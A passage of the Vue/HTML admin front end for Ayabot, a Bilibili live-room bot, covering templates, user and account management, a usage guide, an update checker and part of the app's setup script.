        <p class="text-xs text-gray-500">新建直播间时可选择预设模板快速配置。</p>

        <!-- AI模板列表 -->
        <div>
            <h3 class="text-sm font-bold mb-2">🤖 AI回复模板</h3>
            <div v-if="llmTemplates.length === 0" class="text-xs text-gray-400 py-2">暂无模板</div>
            <div v-for="(t, ti) in llmTemplates" :key="ti" class="border rounded p-3 flex items-center justify-between mb-2">
                <div>
                    <span class="font-bold text-sm">{{ t.name }}</span>
                    <span class="text-xs text-gray-400 ml-2">{{ t.config.model || t.config.provider || '' }}</span>
                </div>
                <button @click="deleteTemplate('llm', t.name)" class="bg-red-50 hover:bg-red-100 text-red-500 px-3 py-1 rounded text-xs font-medium">删除</button>
            </div>
        </div>

        <!-- 机器人模板列表 -->
        <div>
            <h3 class="text-sm font-bold mb-2">🤖 机器人配置模板</h3>
            <div v-if="botTemplates.length === 0" class="text-xs text-gray-400 py-2">暂无模板</div>
            <div v-for="(t, ti) in botTemplates" :key="ti" class="border rounded p-3 flex items-center justify-between mb-2">
                <div>
                    <span class="font-bold text-sm">{{ t.name }}</span>
                    <span class="text-xs text-gray-400 ml-2">{{ botTplSummaryText(t.config) }}</span>
                </div>
                <button @click="deleteTemplate('bot', t.name)" class="bg-red-50 hover:bg-red-100 text-red-500 px-3 py-1 rounded text-xs font-medium">删除</button>
            </div>
        </div>

        <!-- 添加模板弹窗 -->
        <div v-if="showAddTemplate" class="fixed inset-0 bg-black/40 flex items-center justify-center z-50">
            <div class="bg-white rounded-xl shadow-lg w-full max-w-lg mx-4" @click.stop>
                <div class="p-4 border-b flex items-center justify-between">
                    <h3 class="font-bold text-lg">📋 {{ showAddTemplate === 'llm' ? 'AI回复模板' : '机器人配置模板' }}</h3>
                    <button @click="showAddTemplate = null" class="text-gray-400 hover:text-gray-600 text-xl">✕</button>
                </div>
                <div class="p-4 space-y-3">
                    <label class="text-xs text-gray-500 block">模板名称
                        <input type="text" v-model="templateFormName" class="border p-2 rounded w-full text-sm mt-1" placeholder="例如：标准AI配置">
                    </label>
                    <div class="text-xs text-gray-500">
                        从已有房间导入配置：
                        <select v-model="templateFormImportRoom" class="border p-2 rounded w-full text-sm mt-1">
                            <option value="">请选择房间...</option>
                            <option v-for="r in rooms" :key="r.room_id" :value="r.room_id">#{{ r.room_id }} {{ r.room_name || '' }}</option>
                        </select>
                    </div>
                    <button @click="saveTemplate" :disabled="savingTemplate"
                            class="bg-blue-500 hover:bg-blue-600 text-white px-4 py-2 rounded text-sm">
                        {{ savingTemplate ? '保存中...' : '保存模板' }}
                    </button>
                    <div v-if="templateFormMsg" class="text-sm" :class="templateFormOk ? 'text-green-600' : 'text-red-500'">{{ templateFormMsg }}</div>
                </div>
            </div>
        </div>
    </div>

    <!-- ══════ 全局控制 ══════ -->
    <div class="bg-white p-6 rounded-xl shadow-sm space-y-4 mt-4">
        <h2 class="text-lg font-bold">🔄 全局控制</h2>
        <div class="flex flex-wrap gap-3 items-center">
            <button @click="restartAllBots" :disabled="restartingAll"
                    class="bg-yellow-500 hover:bg-yellow-600 text-white px-5 py-2 rounded text-sm">
                {{ restartingAll ? '重启中...' : '🔄 重启所有机器人' }}
            </button>
            <span v-if="restartAllMsg" class="text-sm" :class="restartAllOk ? 'text-green-600' : 'text-red-500'">{{ restartAllMsg }}</span>
        </div>
    </div>
</div>

<!-- ══════ 用户管理 ══════ -->
<div v-if="tab==='users'" class="max-w-full sm:max-w-3xl mx-auto px-2 sm:px-0">
    <div class="bg-white p-4 sm:p-6 rounded-xl shadow-sm space-y-4">
        <div class="flex items-center justify-between">
            <h2 class="text-lg font-bold">👥 用户管理</h2>
            <button @click="openAddUser" class="bg-green-500 hover:bg-green-600 text-white px-4 py-2 rounded text-sm">➕ 添加用户</button>
        </div>

        <div v-if="showUserForm" class="border rounded-lg p-4 bg-gray-50 space-y-3">
            <h3 class="text-sm font-bold">{{ editingUser ? '编辑用户' : '添加用户' }}</h3>
            <div class="grid grid-cols-2 gap-3">
                <label class="text-xs text-gray-500">用户名
                    <input type="text" v-model="userFormUsername" :disabled="!!editingUser" class="border p-2 rounded w-full text-sm mt-1">
                </label>
                <label class="text-xs text-gray-500">密码 <span v-if="editingUser" class="text-gray-400">(留空不修改)</span>
                    <input type="password" v-model="userFormPassword" :placeholder="editingUser ? '留空不修改' : ''" class="border p-2 rounded w-full text-sm mt-1">
                </label>
                <label class="text-xs text-gray-500">角色
                    <select v-model="userFormRole" class="border p-2 rounded w-full text-sm mt-1">
                        <option value="user">普通用户</option>
                        <option value="admin">管理员</option>
                    </select>
                </label>
            </div>
            <label class="text-xs text-gray-500">授权直播间</label>
            <div v-if="userFormRole === 'user'" class="relative">
                <button @click="showUserRoomDropdown = !showUserRoomDropdown"
                        class="border rounded w-full text-sm p-2 text-left bg-white flex items-center justify-between">
                    <span v-if="userFormRooms.length === 0" class="text-gray-400">选择房间...</span>
                    <span v-else class="text-gray-700">{{ userFormRooms.length }} 个房间已选</span>
                    <span class="text-gray-400">▼</span>
                </button>
                <div v-if="showUserRoomDropdown" class="absolute z-50 mt-1 bg-white border rounded shadow-lg w-full max-h-48 overflow-y-auto">
                    <div v-for="r in allRooms" :key="r.room_id"
                         class="flex items-center gap-2 px-3 py-2 hover:bg-gray-50 cursor-pointer text-sm"
                         @click="toggleUserRoom(r.room_id)">
                        <input type="checkbox" :checked="userFormRooms.includes(r.room_id)" class="w-3.5 h-3.5">
                        <span>{{ r.room_name || ('#'+r.room_id) }}</span>
                    </div>
                    <div v-if="!allRooms.length" class="text-xs text-gray-400 px-3 py-2">暂无房间</div>
                </div>
            </div>
            <div v-if="userFormRole !== 'user'" class="text-xs text-gray-400 mt-1">管理员可查看所有直播间</div>
            <div class="flex gap-2 mt-2">
                <button @click="saveUserForm" :disabled="savingUserForm"
                        class="bg-blue-500 hover:bg-blue-600 text-white px-4 py-2 rounded text-sm">
                    {{ savingUserForm ? '保存中...' : (editingUser ? '保存' : '添加') }}
                </button>
                <button @click="showUserForm = false; editingUser = null" class="bg-gray-200 hover:bg-gray-300 px-4 py-2 rounded text-sm">取消</button>
            </div>
            <div v-if="userFormMsg" class="text-sm" :class="userFormOk ? 'text-green-600' : 'text-red-500'">{{ userFormMsg }}</div>
        </div>

        <div v-if="adminUsers.length === 0" class="text-sm text-gray-400 text-center py-8">暂无用户</div>
        <div v-for="u in adminUsers" :key="u.username"
             class="border rounded-lg p-4 flex items-center justify-between">
            <div>
                <div class="font-bold text-sm">
                    {{ u.username }}
                    <span class="text-xs ml-2 px-2 py-0.5 rounded"
                          :class="u.role === 'admin' ? 'bg-red-100 text-red-600' : 'bg-blue-100 text-blue-600'">{{ u.role === 'admin' ? '管理员' : '普通用户' }}</span>
                </div>
                <div class="text-xs text-gray-500 mt-1">
                    授权房间: {{ u.role === 'admin' ? '全部直播间' : (u.allowed_rooms?.length ? u.allowed_rooms.join(', ') : '无') }}
                </div>
            </div>
            <div class="flex gap-2">
                <button @click="editUser(u)" class="bg-blue-50 hover:bg-blue-100 text-blue-600 px-3 py-1.5 rounded text-xs font-medium">编辑</button>
                <button v-if="u.username !== loginUser" @click="deleteUser(u.username)" class="bg-red-50 hover:bg-red-100 text-red-500 px-3 py-1.5 rounded text-xs font-medium">删除</button>
            </div>
        </div>
    </div>

    <!-- ── B站账号（合并到用户管理） ── -->
    <div class="bg-white p-4 sm:p-6 rounded-xl shadow-sm space-y-4 mt-4">
        <div class="flex items-center justify-between">
            <h2 class="text-lg font-bold">🤖 B站账号</h2>
            <button @click="toggleNewAccount"
                    class="bg-blue-500 hover:bg-blue-600 text-white px-4 py-2 rounded text-sm">
                {{ showNewAccount ? '取消' : '📱 扫码登录' }}
            </button>
        </div>

        <div v-if="showNewAccount" class="border rounded-lg p-4 bg-gray-50 space-y-3">
            <h3 class="text-sm font-bold">扫码登录 B站 账号</h3>
            <p class="text-xs text-gray-500">用 B站 App 扫描二维码即可登录，系统自动识别账号。</p>
            <button @click="startAccountLogin" :disabled="accountLoggingIn"
                    class="bg-blue-500 hover:bg-blue-600 text-white px-4 py-2 rounded text-sm">
                {{ accountLoggingIn ? '请稍候...' : '生成二维码' }}
            </button>
            <div v-if="accountQrImage" class="flex flex-col items-center space-y-2">
                <img :src="accountQrImage" class="border-2 border-gray-200 rounded-lg" style="width:180px;height:180px">
                <div class="flex items-center gap-2">
                    <span class="inline-block w-3 h-3 rounded-full bg-green-400 animate-pulse"></span>
                    <span class="text-sm">请用 B站 App 扫码</span>
                </div>
                <div v-if="accountQrState === 'scanned'" class="text-yellow-600 text-sm">已扫码，请在手机上确认</div>
                <div v-if="accountQrState === 'done'" class="text-green-600 text-sm font-bold">✅ 登录成功，即将返回...</div>
                <div v-if="accountQrState === 'timeout' || accountQrState === 'expired'" class="text-red-500 text-sm">⏰ 二维码已过期</div>
                <div v-if="accountQrState === 'error'" class="text-red-500 text-sm">{{ accountQrError }}</div>
                <div v-if="accountQrState === 'waiting' || accountQrState === 'scanned' || accountQrState === 'timeout' || accountQrState === 'expired'" class="flex gap-2 justify-center">
                    <button @click="refreshQrCode" class="bg-blue-500 hover:bg-blue-600 text-white px-4 py-1.5 rounded text-sm">🔄 刷新二维码</button>
                </div>
            </div>
        </div>

        <div v-if="!accounts || accounts.length === 0" class="text-sm text-gray-400 text-center py-8">暂无已登录的 B站 账号。</div>
        <div v-if="accounts && accounts.length > 1" class="flex justify-end">
            <button @click="verifyAllAccounts" :disabled="verifyingAll" class="bg-blue-50 hover:bg-blue-100 text-blue-600 px-3 py-1.5 rounded text-xs font-medium">
                {{ verifyingAll ? (`验证中 ${verifyQueue.length + 1}/${accounts.length}...`) : '🔍 一键检测所有' }}
            </button>
        </div>
        <div v-for="a in accounts" :key="a.uid" class="border rounded-lg p-4 flex items-center justify-between">
            <div>
                <div class="font-bold text-sm">
                    <template v-if="editingNickname === a.uid">
                        <input type="text" v-model="a.editNick" class="border p-1 rounded text-sm w-32" @keyup.enter="saveNickname(a)">
                        <button @click="saveNickname(a)" class="text-blue-500 text-xs ml-1">保存</button>
                        <button @click="editingNickname = null" class="text-gray-400 text-xs ml-1">取消</button>
                    </template>
                    <template v-else>
                        <span @click="startEditNickname(a)" class="cursor-pointer hover:text-blue-600">{{ a.nickname || '未命名' }}</span>
                        <button @click="startEditNickname(a)" class="text-gray-400 hover:text-blue-500 text-xs ml-1">✏️</button>
                    </template>
                </div>
                <div class="text-xs text-gray-500 mt-1">UID: {{ a.uid }}</div>
                <div v-if="a.linked_rooms && a.linked_rooms.length" class="text-xs text-gray-400 mt-1">
                    关联房间: <span v-for="(lr, li) in a.linked_rooms" :key="lr.room_id">{{ lr.room_id }}<span v-if="li < a.linked_rooms.length-1">, </span></span>
                </div>
                <div v-else class="text-xs text-gray-400 mt-1">未关联房间（可在房间详情设置中绑定）</div>
            </div>
            <div class="flex gap-2 items-center">
                <button @click="verifyAccount(a.uid)" :disabled="a.verifying" :title="a.credential_unknown ? (a.credential_error || '无法连接 B站 校验接口') : ''" class="bg-gray-100 hover:bg-gray-200 px-2.5 py-1.5 rounded text-xs font-medium" :class="{'text-green-600':a.credential_ok===true,'text-red-500':a.credential_ok===false,'text-amber-600':a.credential_unknown,'text-gray-600':!a.credential_ok && !a.credential_unknown}">
                    {{ a.verifying ? '验证中...' : (a.credential_ok === true ? '✅ 有效' : (a.credential_ok === false ? '❌ 失效' : (a.credential_unknown ? '⚠️ 没检查成' : '验证'))) }}
                </button>
                <button @click="deleteAccount(a.uid, a.nickname)" class="bg-red-50 hover:bg-red-100 text-red-500 px-2.5 py-1.5 rounded text-xs font-medium">删除</button>
            </div>
        </div>
    </div>
</div>
<div v-if="tab==='help'" class="max-w-3xl mx-auto">
    <div class="bg-white p-6 rounded-xl shadow-sm space-y-6 text-sm leading-relaxed">
        <h2 class="text-lg font-bold">📖 使用指南</h2>
        <!-- 官网入口：放在最显眼的位置（下载、功能说明、常见问题都在上面） -->
        <a href="https://ayabot.jianke-yu.online" target="_blank" rel="noopener"
           class="flex items-center gap-3 bg-gradient-to-r from-pink-50 to-sky-50 border border-pink-200 rounded-lg p-3 hover:border-pink-300 transition no-underline">
            <span class="text-2xl shrink-0">🌐</span>
            <span class="flex-1 min-w-0">
                <span class="block font-bold text-[13px] sm:text-sm text-gray-800 break-words">官网 · ayabot.jianke-yu.online</span>
                <span class="block text-xs text-gray-500 mt-0.5">最新版下载（国内线路自动测速）、功能说明、常见问题</span>
            </span>
            <span class="hidden sm:inline text-xs text-blue-500 whitespace-nowrap shrink-0">打开 ↗</span>
        </a>
        <div class="bg-blue-50 border border-blue-200 rounded-lg p-4 space-y-3">
            <h3 class="font-bold text-blue-700">🚀 快速开始</h3>
            <ol class="list-decimal pl-4 space-y-2 text-xs">
                <li><strong class="text-blue-600">登录 B站 账号</strong> — 进入「用户管理」→「B站账号」→「扫码登录」，用 B站 App 扫描二维码完成登录。机器人需要通过你的账号发送弹幕。</li>
                <li><strong class="text-blue-600">新建直播间</strong> — 进入「房间管理」→「新建房间」，填写主播 UID 和直播间号，关联上一步登录的 B站 账号。</li>
                <li><strong class="text-blue-600">配置并启动</strong> — 创建后在房间详情中按需配置功能开关、回复模板、AI 回复等，然后点击「启动」按钮。</li>
                <li><strong class="text-blue-600">创建主播账号（可选）</strong> — 如果是帮别人部署，可在「用户管理」中新建「普通用户」账号并授权指定房间，对方登录后仅可查看/导出自己房间的数据。</li>
            </ol>
        </div>
        <div>
            <h3 class="font-bold text-blue-600 mb-1">🎯 弹幕命令</h3>
            <table class="w-full text-xs border-collapse">
                <thead><tr class="bg-gray-100"><th class="border p-1 text-left">命令</th><th class="border p-1 text-left">说明</th></tr></thead>
                <tbody>
                    <tr><td class="border p-1"><code>#签到</code></td><td class="border p-1">每日签到（直播场次连续签到）</td></tr>
                    <tr><td class="border p-1"><code>#抽签</code></td><td class="border p-1">今日运势抽签（支持自定义签文）</td></tr>
                    <tr><td class="border p-1"><code>#今日盲盒:用户名</code></td><td class="border p-1">今日盲盒统计，不加用户名查自己</td></tr>
                    <tr><td class="border p-1"><code>#本月盲盒:用户名</code></td><td class="border p-1">本月盲盒统计，不加用户名查自己</td></tr>
                    <tr><td class="border p-1"><code>#&lt;唤醒词&gt; &lt;聊天&gt;</code></td><td class="border p-1">AI 智能回复</td></tr>
                    <tr><td class="border p-1"><code>#帮助</code></td><td class="border p-1">显示所有命令</td></tr>
                </tbody>
            </table>
            <p class="text-xs text-gray-400 mt-2">开启「免#指令」后可不带 # 前缀触发指令。
            开启「AI免#前缀唤醒」后弹幕以唤醒词开头即触发 AI。</p>
        </div>
        <div class="pt-4 border-t border-gray-200">
            <p class="text-xs text-gray-400 text-center">
                <a href="https://ayabot.jianke-yu.online" target="_blank" rel="noopener" class="text-blue-500 hover:underline">🌐 官网</a>
                <span class="mx-1">·</span>
                <a href="https://github.com/yujianke100/ayabot" target="_blank" rel="noopener" class="text-blue-500 hover:underline">⭐ 去 GitHub 给个 Star</a>
                <span class="mx-1">·</span>
                本软件<span class="text-red-500 font-bold">完全免费</span>，以 GPLv3 协议开源
                <span class="block mt-1" data-ayabot-version="__AYABOT_VERSION__">Ayabot __AYABOT_VERSION__</span>
                <button @click="checkUpdate" class="mt-3 w-full sm:w-auto bg-blue-50 hover:bg-blue-100 text-blue-600 font-medium px-5 py-2.5 rounded-lg text-sm">🔍 检查更新</button>
            </p>
            <div class="mt-4 pt-4 border-t border-gray-100 text-center">
                <p class="text-xs text-gray-500 mb-3">☕ 觉得好用？请作者喝杯咖啡吧 ❤️</p>
                <div class="flex justify-center gap-6">
                    <div class="text-center">
                        <img src="/figs/alipay.jpg" width="150" height="150" alt="支付宝" class="rounded-xl border inline-block">
                        <p class="text-xs text-gray-400 mt-1">支付宝</p>
                    </div>
                    <div class="text-center">
                        <img src="/figs/wechat.png" width="150" height="150" alt="微信" class="rounded-xl border inline-block">
                        <p class="text-xs text-gray-400 mt-1">微信</p>
                    </div>
                </div>
            </div>
        </div>
    </div>
</div>

                <!-- ── 检查更新弹窗 ── -->
                <div v-if="showUpdateModal" class="fixed inset-0 bg-black/40 flex items-center justify-center z-50">
                    <div class="bg-white rounded-xl shadow-lg w-full max-w-sm mx-4 p-6 text-center space-y-4" @click.stop>
                        <div v-if="updateChecking" class="py-8">
                            <p class="text-gray-500">正在检查更新...</p>
                            <p class="text-[11px] text-gray-400 mt-1">并发测速国内线路，通常 1 秒内完成</p>
                        </div>
                        <div v-else-if="updateError" class="py-4">
                            <p class="text-red-500 text-lg mb-2">❌ 检查失败</p>
                            <p class="text-xs text-gray-500">{{ updateError }}</p>
                        </div>
                        <div v-else-if="updateData">
                            <p class="text-4xl mb-3">{{ updateData.hasUpdate ? '📢' : '✅' }}</p>
                            <p class="text-lg font-bold mb-2">
                                {{ updateData.hasUpdate ? '发现新版本！' : '已是最新版本' }}
                            </p>
                            <p class="text-sm text-gray-600">
                                当前版本：<span class="font-mono">{{ updateData.current }}</span>
                            </p>
                            <p v-if="updateData.hasUpdate" class="text-sm text-gray-600">
                                最新版本：<span class="font-mono font-bold text-green-600">{{ updateData.latest }}</span>
                            </p>
                            <div v-if="updateData.hasUpdate" class="pt-3 space-y-2">
                                <a v-if="updateData.recommended" :href="updateData.recommended.url" target="_blank"
                                   class="block w-full bg-green-500 hover:bg-green-600 text-white px-4 py-2 rounded text-sm">
                                   📥 下载 {{ updateData.latest }}
                                   <span class="text-xs opacity-80">
                                       （{{ updateData.recommended.name === 'GitHub' ? 'GitHub 直连' : '国内镜像 ' + updateData.recommended.name }}{{ updateData.recommended.stale ? '，该线路缓存未更新' : '' }}）
                                   </span>
                                </a>
                                <div v-if="updateData.downloads && updateData.downloads.length > 1" class="text-left">
                                    <p class="text-[11px] text-gray-400 mb-1">
                                        其他线路（已自动测速，✅ 可用 / ⏱ 未测速 / ❌ 不通）：
                                    </p>
                                    <div class="space-y-1 max-h-56 overflow-y-auto">
                                        <a v-for="d in updateData.downloads" :key="d.name" :href="d.url" target="_blank"
                                           class="flex items-center justify-between gap-2 text-xs px-2 py-1 rounded hover:bg-gray-50"
                                           :class="d.ok && !d.stale ? 'text-gray-600' : 'text-gray-400'">
                                            <span>{{ d.ok ? (d.stale ? '⚠️' : '✅') : (d.skipped ? '⏱' : '❌') }} {{ d.name === 'GitHub' ? 'GitHub 直连' : d.name }}<span v-if="d.stale" class="text-[10px] text-amber-600 ml-1">缓存旧版</span></span>
                                            <span class="font-mono text-[10px]">{{ d.ok ? d.ms + 'ms' : (d.skipped ? '未测速' : (d.status || '超时')) }}</span>
                                        </a>
                                    </div>
                                </div>
                                <a :href="updateData.url" target="_blank"
                                   class="block w-full bg-blue-50 hover:bg-blue-100 text-blue-600 px-4 py-2 rounded text-sm">
                                   📄 查看 Release 页面
                                </a>
                            </div>
                            <div class="pt-3">
                                <button @click="viewChangelog"
                                        class="w-full bg-purple-50 hover:bg-purple-100 text-purple-600 font-medium px-4 py-2 rounded text-sm">
                                    📝 查看更新日志
                                </button>
                            </div>
                            <p v-if="updateData" class="text-[10px] text-gray-400">
                                线路 {{ updateData.metaSource || '未知' }} ·
                                <template v-if="updateData.cached">缓存结果（{{ updateData.cacheAge }} 秒前测的）</template>
                                <template v-else>耗时 {{ (updateData.elapsedMs / 1000).toFixed(1) }}s</template>
                            </p>
                        </div>
                        <div class="pt-2">
                            <button v-if="updateData && updateData.hasUpdate" @click="ignoreUpdate"
                                    class="text-xs text-gray-400 hover:text-gray-600 underline mr-4">忽略此版本</button>
                            <button @click="showUpdateModal = false" class="text-gray-400 hover:text-gray-600 text-sm">关闭</button>
                        </div>
                    </div>
                </div>

                <!-- 更新日志弹窗 -->
                <div v-if="showChangelog" class="fixed inset-0 bg-black/40 flex items-center justify-center z-50">
                    <div class="bg-white rounded-xl shadow-lg w-full max-w-lg mx-4 max-h-[70vh] flex flex-col" @click.stop>
                        <div class="p-4 border-b flex items-center justify-between shrink-0">
                            <h3 class="font-bold text-lg">📝 更新日志</h3>
                            <button @click="showChangelog = false" class="text-gray-400 hover:text-gray-600 text-xl">✕</button>
                        </div>
                        <div class="p-4 overflow-y-auto flex-1 text-sm leading-relaxed whitespace-pre-wrap"
                             v-html="renderMarkdown(changelogContent)">
                        </div>
                    </div>
                </div>

</div><!-- /loggedIn -->
</div>

<script>
const {createApp, ref, computed, watch, nextTick} = Vue;
createApp({
    setup() {
        const loggedIn = ref(document.cookie.includes('session='));
        const loginUser = ref('');
        const loginPass = ref('');
        const loginErr = ref('');
        // 会话过期的统一引导。
        //
        // 整个前端有 77 处 fetch()，只有 16 处自己判了 `res.status === 401`；
        // 其余（排行榜、导出、房间配置保存、账号管理、日志、统计自检…）在会话
        // 过期后都会走到 `if (!res.ok) throw new Error(await res.text())` →
        // 界面上写「加载失败: {"error":"unauthorized"}」，页面还是那个坏页面。
        // 用户看到的是「一打开就报错」，而不是「请重新登录」。
        //
        // 这里在一个地方兜：包一层 window.fetch。
        // **但不能一遇 401 就把整页切回登录框** —— 页面上同时有十几个请求在飞，
        // 一个 401 就把用户正在编辑的表单、正在看的日志全清掉，比报错更糟
        // （自检里也直接崩：`check_ui_dom` 故意打桩 401 的场景全被切走）。
        // 所以只立一面「已过期」的横幅，由用户自己决定什么时候重新登录。
        const sessionExpired = ref(false);
        function reloginNow() {
            sessionExpired.value = false;
            loginErr.value = '登录已过期，请重新登录';
            loggedIn.value = false;
        }
        (function () {
            const _origFetch = window.fetch.bind(window);
            window.fetch = async function (...args) {
                const res = await _origFetch(...args);
                // 登录接口自己的 401 是「密码错了」，由 doLogin 处理，不是会话过期
                if (res.status === 401 && !String(args[0] || '').includes('/api/login')) {
                    sessionExpired.value = true;
                }
                return res;
            };
        })();
        const tab = ref('rooms');
        const userRole = ref('');
        const mustResetPwd = ref(false);

        // 修改密码
        const showChangePwd = ref(false);
        const changePwdOld = ref('');
        const changePwdNew = ref('');
        const changePwdConfirm = ref('');
        const changePwdNewUser = ref('');
        const changePwdMsg = ref('');
        const changePwdOk = ref(false);
        const changingPwd = ref(false);

        // 用户菜单
        const showUserMenu = ref(false);

        // 管理员用户管理
        const adminUsers = ref([]);
        const showUserForm = ref(false);
        const editingUser = ref(null);
        const userFormUsername = ref('');
        const userFormPassword = ref('');
        const userFormRole = ref('user');
        const userFormRooms = ref([]);
        const showUserRoomDropdown = ref(false);
        const savingUserForm = ref(false);
        const userFormMsg = ref('');
        const userFormOk = ref(false);

        // Room detail
        const selectedRoom = ref(null);
        const roomSubTab = ref('ranking');
        const roomSubTabs = computed(() => {
            const tabs = [
                {key: 'ranking', label: '送礼排行'},
                {key: 'export', label: '精美导出'},
                {key: 'danmaku', label: '弹幕记录'},
            ];
            if (userRole.value === 'admin') {
                tabs.push(
                    {key: 'llm', label: 'AI回复'},
                    {key: 'config', label: '机器人配置'},
                    {key: 'manage', label: '数据管理'},
                    {key: 'log', label: '📋 日志'},
                );
            }
            return tabs;
        });
        const newRoomAccount = ref('');
        const selectedRoomAccount = ref('');
        const accountAssignMsg = ref('');
        const accountAssignOk = ref(false);
        const accountRestarting = ref(false);

        // Accounts management
        const accounts = ref([]);
        const showNewAccount = ref(false);
        const newAccountUid = ref(0);
        const accountLoggingIn = ref(false);
        const accountQrImage = ref('');
        const accountQrState = ref('idle');
        const accountQrError = ref('');
        const accountSessionId = ref('');
        let accountsPollTimer = null;

        // Ranking
        // 「今天」一律用后端配置时区的日期。toISOString() 是 UTC 日期，
        // 东八区 0~8 点会拿到昨天，导出/查询默认日期就会错一天。
        const serverToday = ref(new Date().toLocaleDateString('sv-SE'));
        async function syncServerTime() {
            const prev = serverToday.value;
            try {
                const res = await fetch('/api/time', {credentials: 'include'});
                if (!res.ok) return;
                const d = await res.json();
                if (!d || !d.today || d.today === prev) return;
                serverToday.value = d.today;
                // 已经渲染出去的默认日期也得跟着改，否则用户看到的还是浏览器本地那天
                // （只在用户没手动改过时才覆盖）
                if (rStart.value === prev) rStart.value = d.today;
                if (rEnd.value === prev) rEnd.value = d.today;
                if (eDate.value === prev) eDate.value = d.today;
                if (eSelectedDates.value.length === 1 && eSelectedDates.value[0] === prev) {
                    eSelectedDates.value = [d.today];
                }
            } catch (e) { /* 拿不到就退回浏览器本地日期 */ }
        }
        const rStart = ref(serverToday.value);
        const rEnd   = ref(serverToday.value);
        const rType  = ref('all');
        const ranking = ref([]);
        const errRanking = ref('');
        // 上舰（大航海）记录
        const guardItems = ref([]);
        const guardTotals = ref(null);
        function fmtGuardTime(ts) {
            if (!ts) return '';
            const d = new Date(ts * 1000);
            return d.toLocaleString('zh-CN', {month:'2-digit', day:'2-digit', hour:'2-digit', minute:'2-digit'});
        }
        async function loadGuards() {
            const roomId = selectedRoom.value?.room_id;
            if (!roomId) return;
            try {
                const params = new URLSearchParams();
                if (rStart.value) params.set('rStart', rStart.value);
                if (rEnd.value) params.set('rEnd', rEnd.value);
                const res = await fetch(`/api/rooms/${roomId}/guards?${params}`, {credentials: 'include'});
                if (!res.ok) return;
                const data = await res.json();
                if (!_roomStillCurrent(roomId)) return;   // 切房间了，这份是上家的
                guardItems.value = data.items || [];
                guardTotals.value = data.totals || null;
            } catch(e) { /* ignore */ }
        }

        // Export
        const eModeAll = ref(false);  // true=所有人模式
        const eUid = ref(0);
        const eName = ref('');
        const eDate = ref(serverToday.value);
        const eSelectedDates = ref([serverToday.value]);  // 数组保证响应式
        const eSelectedSet = Vue.computed(() => new Set(eSelectedDates.value));
        const eDateLabel = Vue.computed(() => {
            const arr = eSelectedDates.value.slice().sort();
            if (arr.length > 1) {
                return arr[0] + ' ~ ' + arr[arr.length-1] + ` (${arr.length}天)`;
            }
            if (arr.length === 1) return arr[0];
            return '请选择日期';
        });
        const eAllUserDates = ref([]);
        const eType = ref('all');
        const eSort = ref('uname');
        const eMergeGifts = ref(false);
        const ePerCol = ref(6);
        const eColWidth = ref(340);
        const exportList = ref([]);
        const exporting = ref(false);
        const loadingExport = ref(false);
        const exportDates = ref([]);
        const errExport = ref('');

        // 日历状态
        const showCalendar = ref(false);
        const calYear = ref(new Date().getFullYear());
        const calMonth = ref(new Date().getMonth());
        const exportDatesSet = ref(new Set());

        // 日历天数计算
        const calDays = Vue.computed(() => {
            const year = calYear.value;
            const month = calMonth.value;
            const firstDay = new Date(year, month, 1).getDay();
            const daysInMonth = new Date(year, month + 1, 0).getDate();
            const cells = [];
            for (let i = 0; i < firstDay; i++) cells.push(null);
            for (let d = 1; d <= daysInMonth; d++) {
                const ymd = `${year}-${String(month+1).padStart(2,'0')}-${String(d).padStart(2,'0')}`;
                cells.push({ d, ymd, hasData: exportDatesSet.value.has(ymd) });
            }
            return cells;
        });

        // 手动分列计算
        const exportCols = Vue.computed(() => {
            let items = exportList.value;
            const perCol = Math.max(1, ePerCol.value);
            if (!items.length) return [];

            // 排序（按当前选中的排序规则）
            const s = eSort.value;
            const merge = eMergeGifts.value;
            // 非合并 或 按用户/按时间：先排序再合并
            if (s === 'uname') {
                items = [...items].sort((a, b) => {
                    const g = (b.guard_level || 0) - (a.guard_level || 0);
                    if (g) return g;
                    const n = (a.uname || '').localeCompare(b.uname || '');
                    if (n) return n;
                    return (b.actual_value || 0) - (a.actual_value || 0);
                });
            } else if (s === 'value' && !merge) {
                items = [...items].sort((a, b) => {
                    const v = (b.actual_value || 0) - (a.actual_value || 0);
                    if (v) return v;
                    const g = (b.guard_level || 0) - (a.guard_level || 0);
                    if (g) return g;
                    return (a.uname || '').localeCompare(b.uname || '');
                });
            } else if (s === 'ts' && !merge) {
                items = [...items].sort((a, b) => (a.ts || 0) - (b.ts || 0));
            }

            // 合并相同礼物模式
            if (merge) {
                const merged = new Map();
                for (const item of items) {
                    const key = item.uid + '|' + item.gift_name;
                    if (merged.has(key)) {
                        const existing = merged.get(key);
                        existing.gift_num += item.gift_num;
                        existing.actual_value += item.actual_value;
                        existing.ts = Math.max(existing.ts, item.ts);
                    } else {
                        merged.set(key, { ...item, id: key });
                    }
                }
                items = [...merged.values()];
                // 合并后按价值排序（按合并总价）
                if (s === 'value') {
                    items.sort((a, b) => {
                        const v = (b.actual_value || 0) - (a.actual_value || 0);
                        if (v) return v;
                        const g = (b.guard_level || 0) - (a.guard_level || 0);
                        if (g) return g;
                        return (a.uname || '').localeCompare(b.uname || '');
                    });
                }
            }

            const cols = [];
            for (let i = 0; i < items.length; i += perCol) {
                cols.push(items.slice(i, i + perCol));
            }
            return cols;
        });

        // Manage
        const delDate = ref('');
        const delResult = ref('');

        // 统计自检 / 修复
        const statsBusy = ref(false);
        const statsMsg = ref('');
        const statsOk = ref(true);
        const statsRows = ref([]);
        const statsDirty = ref(false);   // 自检发现有偏差才允许重算
        async function statsCheck() {
            const rid = selectedRoom.value?.room_id;
            if (!rid) return;
            statsBusy.value = true;
            statsMsg.value = '';
            try {
                const res = await fetch(`/api/rooms/${rid}/stats_check`, {credentials: 'include'});
                const data = await res.json();
                if (!res.ok) throw new Error(data.error || res.status);
                const g = data.gift_mismatch || [];
                const b = data.blindbox_mismatch || [];
                statsRows.value = g.slice(0, 20);
                statsDirty.value = !data.ok;
                statsOk.value = !!data.ok;
                if (data.ok) {
                    statsMsg.value = '✅ 明细与汇总一致，没有发现问题';
                } else {
                    statsMsg.value = `⚠️ 发现 ${data.gift_mismatch_count} 处礼物统计偏差` +
                                     (data.blindbox_mismatch_count ? `、${data.blindbox_mismatch_count} 处盲盒统计偏差` : '') +
                                     '（下表按偏差大小排序，最多显示 20 条）';
                }
            } catch (e) {
                statsMsg.value = '自检失败: ' + e.message;
                statsOk.value = false;
            } finally { statsBusy.value = false; }
        }
        async function statsRepair() {
            const rid = selectedRoom.value?.room_id;
            if (!rid) return;
            if (!confirm('按送礼明细重算月度汇总？\n只影响还有明细的月份，不会动到已过保留期的历史汇总。')) return;
